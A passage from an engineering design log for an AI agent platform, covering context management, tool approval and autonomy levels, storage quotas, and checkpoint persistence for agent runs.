runs enforce the same rule: `agents/agent/runtime.py` preflights in `start_agent_run` (before the `ExecutionLog` exists, so `agent_execute` answers 402 naming the provider instead of 202-then-a-dead-run) and again inside `run_agent`, for the schedules and triggers that never pass the view. Tests: `chat/tests/test_account_errors.py`, `agents/tests/test_agent_runtime.py::MissingCredentialTests`.

## H-077 · A text-only model gets a witness, not a caption

Area: pattern  
Files: Backend/docs/VISION_AGENT.md, chat/tests/test_vision.py, chat/turn/prompts.py, chat/vision/, nvidia/nemotron-nano-12b-v2-vl, nvidia/nemotron-parse

**A text-only model gets a witness, not a caption:** an image a model cannot see is not a dead end. `chat/vision/` is a second agent — a cheap NIM VLM (`nvidia/nemotron-nano-12b-v2-vl`) that holds the image in its own context — and the main agent interrogates it through the `ask_vision` tool. A caption is written before anyone knows what will be asked; a witness still has the pixels when the question arrives, and can be asked again. Three things make it safe rather than merely clever. It is **offered only when a witness resolves** (`get_available_tools` filters `ask_vision` out otherwise) because an advertised tool that cannot run is worse than one never offered. It is **bounded** — six questions per image per turn, counted against `TurnContext.turn_id`, which exists for exactly this. And it **surfaces doubt by disagreement**: the measured failure mode is a misread decimal (`4.8` → `48`) that is silent, plausible, deterministic at temperature 0 and unfixed by zooming, so retries and self-consistency cannot catch it — the only signal available is asking `nvidia/nemotron-parse` the same question and reporting when the two readings diverge. The answer is testimony, not sight: `chat/turn/prompts.py` rule 7 forbids "I can see that…". Blocked attachments now carry ids into the system prompt (`history.describe_for_model`) because an agent told a file exists but not its id can only apologise. Design and NIM measurements: `Backend/docs/VISION_AGENT.md`. Tests: `chat/tests/test_vision.py`.

## H-078 · Resolving the witness is cached, because it was the pre-model hot spot

Area: pattern  
Files: —

**Resolving the witness is cached, because it was the pre-model hot spot
(2026-09-13).** `resolve_witness` is three uncached queries (`_configured`,
`_has_key`, `_retired`), and it ran *twice* per chat turn and then again on
every agent iteration — once in `run_chat_turn` and once per pass inside
`get_available_tools` via `_requirement_met("vision")` — for an answer that
cannot change while a run is going. The new `[Latency] pre-model` line put it at
the *entire* pre-model segment on an empty test database, before any real
credential table existed to scan. It is now cached per user for
`WITNESS_CACHE_TTL` (60s, matching `tools_config.overlay` and for its reason:
there is no invalidation hook here, so the TTL is the whole bound). Two things
are load-bearing. **The absence of a witness is cached too** — a user with no
vision credential is exactly the caller who pays all three queries, so caching
only the hit would leave them resolving live on every pass. And a **cache
failure resolves live** rather than answering "no witness": losing the fast path
must not silently take away someone's eyes. Note the test hazard this creates —
the key is a user id and test databases restart their sequences, so cases that
resolve a witness must `cache.clear()` in `setUp`, the same trap
`CredentialManager`'s process-global cache documents.

## H-079 · The system prompt is a baseline, not a scratchpad

Area: pattern  
Files: chat/tests/test_context.py

**The system prompt is a baseline, not a scratchpad:** `prompts.build_system_message` may only contain what is stable for the whole session — the session's own prompt, the core rules, the memory rule. Everything that moves goes to `prompts.build_context_update` and rides as a trailing `system` message in history (the shape `llm.clamp_input` already uses for its trim notice), landing after the prior conversation and before the user's prompt. The clock used to sit in the system message, which meant the request prefix differed on *every single turn* and no provider could ever reuse a cached prefix. Memory-off means no prior conversation, not an empty `history` list — the clock is not recall. The update also carries the session's approval mode (`AUTONOMY_NOTES`: `plan`, `review`, `auto`; nothing for `ask`) — the model planned to delegate in `plan`, where delegation is withheld — and, when `to_wire_history` had to drop the oldest window messages for budget, how many. Tests: `chat/tests/test_context.py`.

## H-080 · A chat's earlier turns come from one place: the database (2026-09-28)

Area: pattern  
Files: chat/tests/test_chat_transcript.py, prune.py

**A chat's earlier turns come from one place: the database (2026-09-28).** Chat keys the checkpointer by session id, and `AgentState.messages` uses the `add_messages` reducer, so each new turn's `[HumanMessage]` was *appended* to every earlier turn's checkpointed transcript — and `agent_node` sent `turn.history + checkpoint`. Every request carried the conversation twice: once windowed and summarised from `ChatMessage`, once in full with every old tool call and result, growing without bound (chat had no curation; `prune.py` drops old checkpoint *rows*, never messages in the latest). It also made `_turn_number` count the whole session's iterations against this turn's limit, so a long chat reached the tool-call cap on a turn's first call. `run_turn(fresh_transcript=True)` (chat only) starts a new turn with `RemoveMessage(REMOVE_ALL_MESSAGES)`; a **resume** never clears, so approvals still resume from their checkpoint. Chat also passes **`resume=`** explicitly (true only for an approve/reject/answer request): Stop cancels the task mid-graph, which leaves nodes pending exactly like a pause, so inferring "resume" from `snapshot.next` made the message after a Stop continue the stopped run — the new text never entered the graph and the old transcript was re-sent (production 2026-09-28; `test_the_message_after_a_stop_starts_a_new_turn`). Agent runs don't pass it: their thread is new every run. With one turn in the checkpoint, chat now also curates (`curation.CHAT_POLICY`: compaction + indexing, no paid fold), because as the orchestrator one chat turn can run many iterations. Found by a test that asserts on what reached the provider on turn 3; every unit test passed with the bug. Tests: `chat/tests/test_chat_transcript.py`.

## H-081 · A conversation keeps its own notes file, read before anything else

Area: pattern  
Files: /Chat/Conversations/, CLAUDE.md, chat/tests/test_context_view.py, chat/tests/test_session_notes.py, chat/turn/context_view.py, chat/turn/session_notes.py, src/features/chat/components/__tests__/chatContextPanel.test.tsx

**A conversation keeps its own notes file, read before anything else
(2026-11-13).** Chat replayed the last `HISTORY_WINDOW` (20) messages and
nothing more, so turn 21 had lost turn 1's goal and decisions *and was not told
they existed*. `chat/turn/session_notes.py` gives every conversation what
`CLAUDE.md` is to a repo: a markdown file under `/Chat/Conversations/`
(`ChatSession.notes_document`) with a summary, decisions, open questions, a
**task index** (id, title, status, outcome, key facts, files, message ids), free
Notes, and **how to get more context** (which tool fetches what). The pipeline
inserts it as the first history message (`PROMPT_HEADER`, never the system
prompt — it changes after every reply). Once a conversation has tasks,
`history.load_history` replays the **current task's messages** (up to
`CURRENT_TASK_MAX_MESSAGES`), everything not yet filed, and a
`RECENT_TAIL_MESSAGES` tail; every other task is a row, opened with
`open_conversation_task` (read, owner-checked). Five rules carry it. **Code owns
the structure, a model only the prose**: after each turn `schedule()` spawns one
detached job per conversation (a second turn asks for a re-run, never a second
job); message ids, files and the current task are filed by code, and a cheap
model (`SESSION_NOTES_*`, else the context-summary pair, platform key,
`SESSION_NOTES_DAILY_CAP`) picks the task and writes summary/outcome/facts — with
no model the index is still kept. **The file is read back**: the prompt reads
the file, and the update absorbs its Summary/Decisions/Open questions/Notes
before writing (`absorb_file`), so a person's edit wins; the task table is
always rebuilt from `notes_state`. **It is working memory, not instructions**: a
turn whose tool trace is instruction-shaped gets no model prose, and
instruction-shaped lines from the model are dropped. **The model may add notes**
with `update_conversation_notes` (in `CHAT_ORCHESTRATOR_EXTRA`, `reversible`,
refused in a tainted turn). **Failure costs the notes, never the turn**: no
file (storage full) means the prompt renders from the state; a deleted file is
written again. A conversation that predates this is backfilled on its next turn
into one "Earlier conversation" task. Memory off neither reads nor files notes.
**The user can see all of it**: the chat settings dialog (gear in the chat
header) has a "What the assistant sees" tab, fed by `GET
/api/chat/sessions/<id>/context/` (`chat/turn/context_view.py`), which builds
its answer from the turn's own functions so it cannot drift from the real
context — a token split (system + memory, notes, replayed messages, tools as
an estimate) against the model's window, the prompt-cache hit rate (last turn,
whole chat, last ten turns; `input_tokens` is the uncached part), the current
plan, the task index with a link to the notes file, the replayed messages,
and the full system prompt. Frontend: `ChatContextView` (fetches, react-query,
never cached) → `ChatContextPanel` (props-only). Not done: handing the notes
path to delegated workers, and a multi-turn benchmark to measure it. Tests:
`chat/tests/test_session_notes.py`, `chat/tests/test_context_view.py`,
`src/features/chat/components/__tests__/chatContextPanel.test.tsx`.

## H-082 · A long run curates its own transcript, and what it cuts stays reachable

Area: pattern  
Files: Backend/docs/CONTEXT_LIFECYCLE.md, chat/tests/test_curation.py, chat/tests/test_curation_e2e.py, chat/turn/curation.py, llm/budget.py

**A long run curates its own transcript, and what it cuts stays reachable.** An agent run has no conversation, only a transcript that grows: `agent_node` resends `history + to_wire(state["messages"])` every iteration, 40 iterations are allowed, and each tool result may be 64k chars. The only thing between that and the provider was `llm.clamp_input`, which had three faults — it dropped one *message* at a time, so an assistant turn could leave while the `tool` messages answering it stayed (a `tool_call_id` referring to nothing, which providers answer with a **400**, so a long run did not degrade, it died); it summed only `content`, and a tool-calling entry keeps its payload in `tool_calls[].arguments`, so the largest entries scored zero; and it applied a flat 96k to an 8k model. All three are closed in `llm/budget.py`, whose unit is the **segment** (an assistant tool-call turn plus its results, indivisible). Above that, `chat/turn/curation.py` is the deliberate version, wired to the builder's three long-dead toggles: `compaction` replaces old tool *results* with a record naming the call (free), `recursiveContext` folds the oldest steps into **exactly one** running note via a cheap model (the agent's own `summaryModel`, else `CONTEXT_SUMMARY_MODEL` — pinned to NVIDIA because that is the provider the platform holds a key for, so the fold works for a user who has connected nothing; charged to `total_tokens` so it counts against the spend cap), and `indexing` archives everything removed to `ToolOutput` so `recall_context` / `read_tool_output` can fetch it — which is why those two are in `RETRIEVAL_TOOLS`, dispatchable always and *offered* only once the run has stored something. Three properties carry it. It **edits graph state**, not the outgoing copy: replacements carry the ids they replace so `add_messages` substitutes them, or every later turn re-archives the same text. It fires at a **watermark** (0.70 of budget, cutting to 0.45) rather than trickling, because curating every turn would rewrite the request prefix on every call and forfeit prefix caching — the clock-in-the-system-prompt trap. And **with indexing off the notices say the text is gone** rather than naming an id nobody wrote. Chat passes `curation.CHAT_POLICY` (compaction + indexing, no fold) since 2026-09-28 — see "A chat's earlier turns come from one place". Design: `Backend/docs/CONTEXT_LIFECYCLE.md`. Tests: `chat/tests/test_curation.py`, and `chat/tests/test_curation_e2e.py` — twenty real turns through the real graph against a stub provider, asserting on what actually left for the provider, because every unit test here passes with the pieces wired to each other wrongly.

## H-083 · A default has to be runnable, and a platform key is what makes it so

Area: pattern  
Files: chat/tests/test_pipeline.py, llm/tests/test_effort.py::ShippedDefaultTests, nvidia/*, openrouter/free, settings/test.py

**A default has to be runnable, and a platform key is what makes it so.**
The shipped defaults are `openrouter` + `openrouter/free` + `medium` effort
(2026-09-03), set on `ChatSession`, on `UserProfile`, and in the frontend's
`DEFAULT_PROVIDER` / `DEFAULT_MODEL` / `DEFAULT_EFFORT` — three copies that
`llm/tests/test_effort.py::ShippedDefaultTests` pins to each other. They moved
off NVIDIA because every `nvidia/*` row answers **410 Gone** upstream, so the
previous default named a model that could not answer; a *router* id is the only
default that survives individual models being retired, because which model
serves it is chosen upstream per request. Two consequences, both load-bearing.
**`OPENROUTER_API_KEY` is now required** — NVIDIA shipped a platform key and
OpenRouter does not, so the move traded a dead model for a missing key, and
without it the picker still *offers* the free router (`is_free` models are
offered before any credential exists) while the turn fails at preflight:
offered but unrunnable. And **whatever the default provider is must have a key
in `settings/test.py`**, which is what 13 `chat/tests/test_pipeline.py` tests
discovered when the default moved — they assert nothing about the provider,
they rely on the shipped default being runnable, which is exactly what a
platform key provides. The seed script's row for the default model must also
declare an `effort=` covering the default level, or the shipped effort is
snapped away on the first message and is not the shipped effort.

## H-084 · Effort is a preference; which rungs exist is a capability, and they are

Area: pattern  
Files: agents/tests/test_effort.py, chat/tests/test_effort_plumbing.py, llm/access.py, llm/effort.py, llm/tests/test_effort.py, llm/tests/test_effort_funnel.py, src/hooks/__tests__/effort.test.ts

**Effort is a preference; which rungs exist is a capability, and they are
decided in different places.** Every current reasoning model takes some version
of "how hard should you think", and every provider spells it differently —
OpenAI sends `reasoning_effort`, OpenRouter wraps it as `reasoning: {effort}`,
Ollama calls it `think`. `llm/effort.py` holds the vocabulary all three
translate from (`LADDER` = `none | minimal | low | medium | high`), and the
spelling stays in the handlers as a `reasoning_payload` hook returning a
*fragment* rather than a value, because the providers disagree about shape and
not just about the field name. Four things carry it. **An empty
`AIModel.effort_levels` is a claim, not an absence** — it says the model has no
effort control, which is why nothing reaches the wire for it; sending
`reasoning_effort` to a model that does not take it is a hard 400 on OpenAI, so
"we have not checked" and "it has none" must look identical downstream, and the
catalogue's default is therefore `()`. **The snap happens in `llm/access.py`
and nowhere else**: it is the only place that knows both what the caller asked
for and what this model serves, and a level the model lacks is moved to its
nearest rung rather than refused — a user picks `high`, then picks a different
model in the same conversation, and failing a turn over a preference is the
wrong trade (ties break *downward*, so a tie-break never costs money). Because
the resolution is synchronous on the hot path, support is read from a cache
`preflight` primes, exactly as `budget.context_window` is and for the same
reason: an `await` added inside `_build_request` is a suspension point in every
model call. **`""` and absent are different values** all the way through — on
the wire (`llm_effort`), in `TurnRequest`, and in the session sync: absent means
the client said nothing so a stored level stands (which is how a client
predating the field keeps working), while `""` is an explicit request for the
model's default and is the only way back *off* the knob. Spelling that guard as
truthiness makes the setting one-way, which is the bug the tests pin. And the
ancillary calls a turn makes on the user's behalf — the curation fold, the
follow-up questions — pass `effort="none"` deliberately: the user chose an
effort for their *answer*, and paying a reasoning pass to compress a transcript
or format three questions is the one place the knob costs money for nothing.
The control is **always rendered**, including for a model with no
rungs, where it says so: hiding it meant a returning user — whose stored model
is whatever they picked before the feature existed, and 19 of 64 catalogue
models have no effort control — saw nothing at all, which reads as "never
built" rather than "not supported here". Absence cannot explain itself, and it
cannot say *pick a different model*.
Tests: `llm/tests/test_effort.py`, `llm/tests/test_effort_funnel.py`,
`chat/tests/test_effort_plumbing.py`, `agents/tests/test_effort.py`,
`src/hooks/__tests__/effort.test.ts` (which pins the ladder against the
backend's, the same way the cron wording is pinned).

## H-085 · A knowledge base an agent may search is a scope, not a label

Area: pattern  
Files: /, chat/tests/test_context_acquisition.py

**A knowledge base an agent may search is a scope, not a label.** The builder's KB selection was read only to print names into the system prompt: `knowledge_base_search` resolved any KB the *user* owned, so an agent configured for one corpus could read every other one — and with `kb_id` omitted it fell through to the user's **default** KB, which need not be one of the agent's at all, so an answer from the wrong corpus looked exactly like an answer from the right one. It is now `kb_scope_for(gathered)` → `TurnContext.kb_scope` → the tool context, built and carried exactly like `FileScope`. **`None` is unrestricted and an empty selection is `None`**, because an agent built before enforcement never had one applied and turning it on must not empty its corpus. No `kb_id` resolves *within the scope* — the single KB if there is one, otherwise a request to name one — never the user's default. All five KB tools honour it including `read_document`, which addresses a *document* id rather than a KB and would otherwise be one call away from making the other four irrelevant. `GRANT_TOOLS['rag']` unlocks all five for a related reason: it unlocked two, while `list_knowledge_bases`' own description tells the model to use `keyword_search` on a keyword KB and `list_documents`/`read_document` on a raw one — the catalogue was instructing the agent to call tools it would then be refused, and a keyword- or raw-backed KB was unreadable. The prompt now carries id, backend and doc count rather than names, because the id is what the tools take and the backend decides which tool can read it at all — a semantic search against a keyword index returns *nothing*, not an error. Tests: `chat/tests/test_context_acquisition.py`.

## H-086 · What a fan-out sends down is bounded too, and shared once

Area: pattern  
Files: chat/tests/test_context_acquisition.py, chat/tests/test_curation_e2e.py

**What a fan-out sends down is bounded too, and shared once.** Worker answers have been capped since delegation existed; the *instructions* were not, and that is the direction that multiplies — a task is copied into every worker's window. `check_delegation_payload` caps task length, briefing length and worker count (`MAX_PARALLEL_WORKERS` capped concurrency only, so fifty tasks still meant fifty full runs), and **refuses rather than truncates**: a trimmed instruction is a worker confidently doing the wrong job, and unlike a tool result arriving from outside, the author is a model that can be told to shorten it. `invoke_subagent` takes a **`briefing`** sent to each worker once instead of the same background pasted into all N tasks; it lands in the worker's system prompt as *context, not instruction*, because a worker that treats its briefing as the job does the wrong one. And `TurnContext.archive_scopes` gives a worker **read-through to its parent's archive** — one hop, read-only, ownership still checked per query — because otherwise curation and delegation work against each other: the parent curates a detail away, delegates a task needing it, and the worker (a fresh thread) cannot reach the text the parent could no longer restate. Tests: `chat/tests/test_context_acquisition.py`, `chat/tests/test_curation_e2e.py`.

## H-087 · Tool output is bounded centrally, and what is cut stays reachable

Area: pattern  
Files: chat/tests/test_tool_output.py, chat/tools/tool_output.py

**Tool output is bounded centrally, and what is cut stays reachable:** every tool that knows what its result costs caps it (deep research 60k, `read_url` 15k, sandbox stdout 20k); nothing capped the ones that don't, above all MCP tools, whose responses come from a third-party server. `chat/tools/tool_output.py` enforces `TOOL_OUTPUT_CHAR_LIMIT` as a backstop *above* every deliberate budget, so a tool that spent its own allowance is never trimmed twice. Over the limit, the full text lands in `ToolOutput` and the model gets a preview that names the omission, the id, and `read_tool_output` — the point is that a truncated result and a genuinely short one must not look alike, which is exactly what `clamp_input`'s silent middle-trim did. Bounding happens *after* the observer and the UI side effects, since by then the only reader left is the model. A failed spill does not fail the tool call; the notice just stops promising an id. `read_tool_output` is withheld until the session has actually spilled something, and is scoped to owner *and* session. Tests: `chat/tests/test_tool_output.py`.

## H-088 · Approval is a policy over the call, not a list of names

Area: pattern  
Files: /api/chat/execute-tool/, chat/tests/test_permissions.py, chat/tools/permissions.py

**Approval is a policy over the call, not a list of names:** `SENSITIVE_TOOLS` holds built-ins, and could never hold MCP tools — their names are minted at runtime from a third-party catalogue, while `credential_injector` hands them the user's real keys. `chat/tools/permissions.py` closes that: a credentialed MCP call is gated unless its name starts with a read-only verb. The allowlist is that way round on purpose — guessing "write" costs a click, guessing "read" sends the email. Reads are exempt in chat because a human wrote the message and is watching; `unattended_policy` withdraws that exemption for agent runs, where neither is true, and `autonomy='full'` opts out entirely via `permissions.never`. `ToolPermission` stores "always allow" so the surviving prompts stay ones the user has not already thought about. `/api/chat/execute-tool/` consults the same policy — it was a way to run exactly the call the loop would have paused for. Tests: `chat/tests/test_permissions.py`.

## H-089 · Autonomy is a ladder with five rungs, and the middle three are the point

Area: pattern  
Files: agents/agent/runtime.py, agents/tests/test_autonomy.py

**Autonomy is a ladder with five rungs, and the middle three are the point.** A user given only "ask about side effects" and "run unattended" picks the second one — once, in advance — and stops reading every prompt thereafter, which is how a permissions system becomes decorative. `AUTONOMY_LADDER` (`agents/agent/runtime.py`) is `plan | review | ask | auto | full`, and each level resolves to a *pair*: the names that gate on sight, and the policy judging the calls no name list could contain. It has to be a pair because MCP names are minted at runtime, so a level defined by names alone would exempt exactly the tools holding the user's credentials. **`auto` gates on `effect`, not on `sensitive`**, because those answer different questions — "what happens if nobody was asked" versus "ask a watching human in chat" — and they disagree in both directions: `write_file` is sensitive yet recoverable (a delete goes through `recycle.trash` into the user's own recycle bin), while `execute_python` is neither. Every tool declares `effect="read" | "reversible" | "irreversible"` on `@tool()`, the same way `parallel` and `sensitive` are declared, and it **defaults to irreversible** so an unregistered name — every MCP tool, always — can never make a loose level looser by accident. **`plan` withholds rather than gates**: a gate the user can approve is `review` with a better name, so the toolbox removes the mutating tools and drops MCP wholesale, and with nothing left to approve `approval_policy_for('plan')` is `never`. Tests: `agents/tests/test_autonomy.py`.

## H-090 · A mode chosen before the run cannot answer a question raised during it

Area: pattern  
Files: agents/tests/test_autonomy.py::MidRunSwitchTests, chat/turn/, chat/turn/steering.py

**A mode chosen before the run cannot answer a question raised during it.** `SubAgent.guardrails['autonomy']` is build-time configuration, decided before anyone knows what the run will do; a person watching it pause for the sixth time on the same recycled file write could otherwise only kill it and edit the agent. So the level is also a *mid-run* message, and it rides the mailbox that already exists for exactly this shape of thing — `chat/turn/steering.py`, drained on the `tools -> steering -> agent` edge. It is a second field rather than an `extras` key because of one difference that matters: a steer is **drained** when delivered, being an instruction to act on once, while a mode is a standing answer that has to survive every later batch. `tools_node` reads it per batch (`TurnContext` is frozen, so nothing can be mutated in place) against `approval_modes`, a table the runtime precomputes because resolving `review` needs the run's toolbox and `chat/turn/` knows nothing about grants. Two deliberate refusals: `plan` is not switchable (the toolbox is already built, so it could only gate, not withdraw), and a change is **not retroactive** — a call already paused still needs an answer, because the looser setting arrived after the question and treating it as an answer is how consent gets laundered. `POST /api/orchestrator/agents/{id}/autonomy/`. Tests: `agents/tests/test_autonomy.py::MidRunSwitchTests`.

## H-091 · An approval that only has "once" and "for ever" will be answered "for ever"

Area: pattern  
Files: agents/tests/test_autonomy.py::ApprovalScopeTests

**An approval that only has "once" and "for ever" will be answered "for ever".** `approve_tool_call` took a boolean `remember`, which wrote `ToolPermission` with an empty `session_key` — a standing allowance over, say, the user's mailbox — and the button offering it said only "remember". Someone who wants to stop being asked for the rest of the run they are watching had no way to say that, so they said "for ever" to get through the afternoon. `scope` is now `once | session | always`, and `session` fills in a column that had existed unwritten since the model was added. The key is passed in rather than taken from `thread_id`, because the two coincide only sometimes: an agent run uses its thread id as its session id, while a chat turn with memory off gets a throwaway `<id>:nomem:<uuid>` and `permissions.is_remembered` matches on the real session id — key it on the thread there and the row is written, matches nothing, and the user is asked again having been told they would not be. Still keyed on the tool and not on the call's arguments: narrowing further needs a way to *show* the user what they are agreeing to, which is a question about the prompt, not about storage. Tests: `agents/tests/test_autonomy.py::ApprovalScopeTests`.

## H-092 · Routes are lazy; the auth screens are not

Area: pattern  
Files: App.tsx

**Routes are lazy; the auth screens are not.** Every page in `App.tsx` is a
`lazyPage(() => import(...))` behind one `<Suspense>`, except Login / Signup /
ForgotPassword / GoogleCallback, which are the first paint. Before this the app
shipped as a single 1.23 MB chunk — the markdown stack and every page's deps
downloaded behind a login screen that uses none of them. (ReactFlow and dagre
were the worst of it; both left with the canvas.) Adding a page means adding it
to the lazy block, not to the static imports.

## H-093 · Nothing returns an unbounded list

Area: pattern  
Files: workflow_backend/thresholds.py

**Nothing returns an unbounded list.** DRF's `DEFAULT_PAGINATION_CLASS`
(`PAGE_SIZE: 20`) never applies to `@api_view` function views, and most of this
API is function views — so "pagination is configured" was true and meaningless.
Caps live in `workflow_backend/thresholds.py` (`EXECUTION_NODE_LOG_LIMIT`,
`EXECUTION_STREAM_LOG_LIMIT`) and a capped response says so in its own body
(`node_logs_truncated`, `truncated`), because a truncated list and a complete
one must not look alike. When adding a list endpoint on a function view, the
cap is yours to set.

## H-094 · Every cap bounded one request; none bounded the loop (2026-10-11)

Area: pattern  
Files: /, chat/tests/test_upload_limits.py, components/explorer/StorageMeter.tsx, core/tests/test_avatar_upload.py, inference/indexing.py, inference/quota.py, inference/tests/test_quota.py, lib/runLimited.ts, src/lib/__tests__/runLimited.test.ts

**Every cap bounded one request; none bounded the loop (2026-10-11).** A file
was capped at 50 MB and an account at nothing, so 1,000 requests an hour was
50 GB an hour onto one volume, and an agent could write until the disk was
full. `inference/quota.py` is the total: `STORAGE_QUOTA_MB` per tier
(env-set, 0 = off) plus `MAX_DOCUMENTS_PER_USER`. Five things carry it.
**Usage is summed, never counted up** — `usage()` adds the size columns the
rows already hold (four indexed sums), because a running counter needs every
writer and deleter to remember it and a drifted counter refuses people with
room. **Trash counts**, since it is on disk until purged, and the refusal says
to empty it. **Each blob is counted once** — see the next rule. **`check()`
sits at the doors bytes come in by**: both upload views (413
`{code: 'STORAGE_FULL'}`), `vfs.write_file`/`write_binary`/`copy` (a
`VfsError` telling the model *not to retry*), `office_edit.create`/`copy` and
a published file snapshot; it is deliberately **not** on what the platform
already paid for (a generated image), nor on a person's edit to an existing
file. An overwrite is charged bytes but not a row, so a full file count still
allows saving over a file. **A chat upload is stored once**: `upload_file`
saved the bytes on `ChatAttachment.file` and again on the `Document` beside
it, so every attachment cost double; now `attachments.store_document` owns the
bytes and the attachment's `file` is the same *name*
(`persist_generated_media` already did this). `office_edit.replace_bytes`
moves that name when a file's bytes are replaced, or the attachment is left
pointing at deleted bytes. Four gaps closed with it. The chat upload route had
**no validation at all** (now `validate_file_upload`, plus
`MAX_ATTACHMENTS_PER_SESSION`); the avatar view assigned the upload straight
to the model, which runs no validators (`_avatar_refusal`: 2 MB, decoded,
PNG/JPEG/GIF/WebP — not SVG); **indexing was a thread per file** at four
call sites while the picker is `multiple` (`inference/indexing.py`, a queue
with `INDEXING_CONCURRENCY` workers that close their DB connections after each
job; the Documents page also sends 3 uploads at a time,
`lib/runLimited.ts`); and **only the recycle sweep ever deleted a file** —
Django never removes a `FileField`'s bytes with its row, so deleting a chat or
a message left them on disk for ever (`signals.drop_document_blob`, which
skips a file another row still names; `purge_session` drops attachment files).
Withdrawing a `file` page now deletes its snapshot. `GET /api/inference/storage/`
feeds `components/explorer/StorageMeter.tsx`. Not done: per-user caps on
agents, chats, KBs and credentials. Tests: `inference/tests/test_quota.py`,
`chat/tests/test_upload_limits.py`, `core/tests/test_avatar_upload.py`,
`src/lib/__tests__/runLimited.test.ts`.

## H-095 · A ticking clock belongs in its own component

Area: pattern  
Files: features/chat/components/ThinkingTimer.tsx

**A ticking clock belongs in its own component.** `features/chat/components/ThinkingTimer.tsx`
owns the 10 Hz interval that used to live in `StandaloneChat` and `ChatPanel`,
where each tick re-rendered the whole transcript and re-parsed every message's
markdown. `MarkdownMessage` is `memo`'d for the same reason. Anything that
updates faster than the user reads gets isolated the same way.

## H-096 · A command is structured input, not a prompt template (2026-09-21)

Area: pattern  
Files: /, /agent, /code-review, /goal, /line, /memory, CommandCard.tsx, CommandPalette.tsx, chat/commands/, chat/tests/test_commands.py, core/memory.py, registry.py, resolve.py, src/lib/__tests__/commands.test.ts

**A command is structured input, not a prompt template (2026-09-21).**
`chat/commands/` is the P10 registry, declared the way tools are
(registration *is* the schema): `registry.py` (`@command`, `Arg` kinds,
`client | action | turn`), `resolve.py` (parse + validate + complete, sharing
predicates with `AgentSerializer`, `visible_servers_sync` and `vfs`), one
module per domain (`agents`, `missions`, `memory`, `review`, `session`,
`library`, `shortcuts`). The client sends `TurnRequest.command = {name, args,
text}` and the backend resolves it; a typed `/line` is parsed by the same
code. Three rules carry it. **One copy**: a frontend template would drift
from the tools, grants and contracts it depends on (the cron-wording
problem), bypass validation, and leave other clients with nothing — so the
registry is backend code. **Consent covers the first action only**: `/agent`
starts the run without the `run_agent` card (like the Run button), `/goal`
does nothing until its confirm sheet is pressed; every later tool call is
gated as usual. **The turn is unchanged**: the expansion rides the trailing
context message (never the system prompt — the clock trap, pinned by the
prefix-cache test), the command is stored on both messages
(`metadata.command`) so the transcript shows a chip and regenerate replays
it, and an unknown line is a 400 under the input, never a model turn.
`/agent` delegates (never hands off) with `caller='chat'` and refuses in
`plan` mode; `/code-review` runs the `reviewer` template under `plan` with
read tools and the new `findings` contract; `/memory` writes through
`core/memory.py`. The mission routes P7 left out (`POST /api/missions/` +
list/pause/resume/cancel) ship here, through the same service
`start_mission` uses. GUI: `CommandPalette.tsx` (leading-`/` only, 44px rows,
sheet on phones) + `CommandCard.tsx` (confirm sheets are the approval).
Tests: `chat/tests/test_commands.py`, `src/lib/__tests__/commands.test.ts`.

## H-097 · A finished run drops its checkpoints; a paused one keeps them

Area: pattern  
Files: chat/turn/agent.py::forget_thread, logs/tests/test_checkpoints.py

**A finished run drops its checkpoints; a paused one keeps them.**
`MemorySaver` has no eviction — no `maxsize`, no TTL — so every super-step it
ever wrote stayed resident for the life of the process, and a run's transcript
grows quadratically in its own iteration count. Agent runs made it sharpest:
each gets a fresh uuid `thread_id` and every fanout worker gets another, so a
finished run's checkpoints could never be reached again and nothing deleted
them. `chat/turn/agent.py::forget_thread` is called on all three terminal paths
(completed, failed, cancelled) and deliberately *not* on `paused`, which is the
one case that still needs its checkpoint — the approval resumes from it. It is
best-effort: failing to free memory must not fail a run that already has its
answer. Tests: `logs/tests/test_checkpoints.py`.

## H-098 · Whether a run survives its process is a setting (2026-09-04)

Area: pattern  
Files: agent.py::get_graph, chat/turn/checkpoints.py, sandbox/engine.py, settings/test.py

**Whether a run survives its process is a setting (2026-09-04).**
`chat/turn/checkpoints.py` selects `memory | sqlite | postgres` from
`AGENT_CHECKPOINTER`, the same one-door shape as `sandbox/engine.py`. In-process
was fine while a run meant a chat turn; an agent run goes 40 iterations across
up to two hours as a *detached task*, so a deploy took it with no error
anywhere — the `ExecutionLog` simply stayed `running` for ever and the user
watched a stream with no producer. Three consequences. The graph is now
**compiled lazily** (`agent.py::get_graph`, with PEP 562 `__getattr__` keeping
`chat_agent_graph` importable): `AsyncSqliteSaver.__init__` calls
`get_running_loop()`, so an eagerly compiled graph could only ever hold an
in-process saver — it silently did, which is the failure this whole change is
about. The saver gets its **own SQLite file**, never `db.sqlite3`, because
checkpoint writes would otherwise take the single write lock on the application
database on every super-step. And a misconfigured `postgres` saver **raises at
startup** rather than degrading to `memory`: durability that silently is not is
worse than never claiming it, because the recovery sweep would then find rows
to resume and no state behind them. Dev defaults to `sqlite`; `settings/test.py`
pins `memory`, since one shared checkpoint file across a test run leaks state
between cases that reuse thread ids.

## H-099 · Production checkpoints are in Postgres, through our own saver (2026-10-01)

Area: pattern  
Files: chat/tests/test_checkpoints.py::PooledPostgresSaverTests

**Production checkpoints are in Postgres, through our own saver (2026-10-01).**
Switched on as-is, the library `AsyncPostgresSaver` failed every chat turn with
`PoolClosed`. Three things were wrong. Its pool is built `open=False`, because
the graph is compiled from sync code, and nothing ever opened it. `setup()`
"MUST be called by the user", and only the recovery sweep called it, which
returns early when there is nothing to recover. And its `_cursor` holds a
process-wide `asyncio.Lock` around every query, so a pool would have queued
every run behind every other, the same way SQLite did. `_pooled_saver_class`
opens the pool and migrates once, under a lock, on first use inside the loop.
It then borrows one pooled connection per query with no global lock, and the
pool uses `check=check_connection`, so a `db` restart costs one reconnect.
`_cursor` is private API, so `langgraph-checkpoint-postgres` stays pinned
exactly. Tests: `chat/tests/test_checkpoints.py::PooledPostgresSaverTests`. They
run against a real server via `AGENT_CHECKPOINT_TEST_DSN`, fail on the old code
with the production error, and must run on Linux: psycopg async cannot use the
Windows event loop.

## H-100 · A run whose process died is swept up, not left running for ever

Area: pattern  
Files: agents/recovery.py, agents/tests/test_recovery.py

**A run whose process died is swept up, not left running for ever.**
`agents/recovery.py` finds `running` rows and either resumes or closes them.
The orphan test uses **only the row and the agent's own declared
`maxRunSeconds`** plus a grace — deliberately not process ids or boot times,
which report every run started by a *sibling* worker as orphaned and kill it
mid-flight. What happens next depends on two separate questions, and conflating
them is the trap: `checkpoints.is_durable()` is about configuration, while
`_has_state(thread_id)` is about *this* run — a saver switched on after a run
started answers yes to the first and no to the second, and resuming there would
redo work already charged for. So a resume needs both, and everything else is
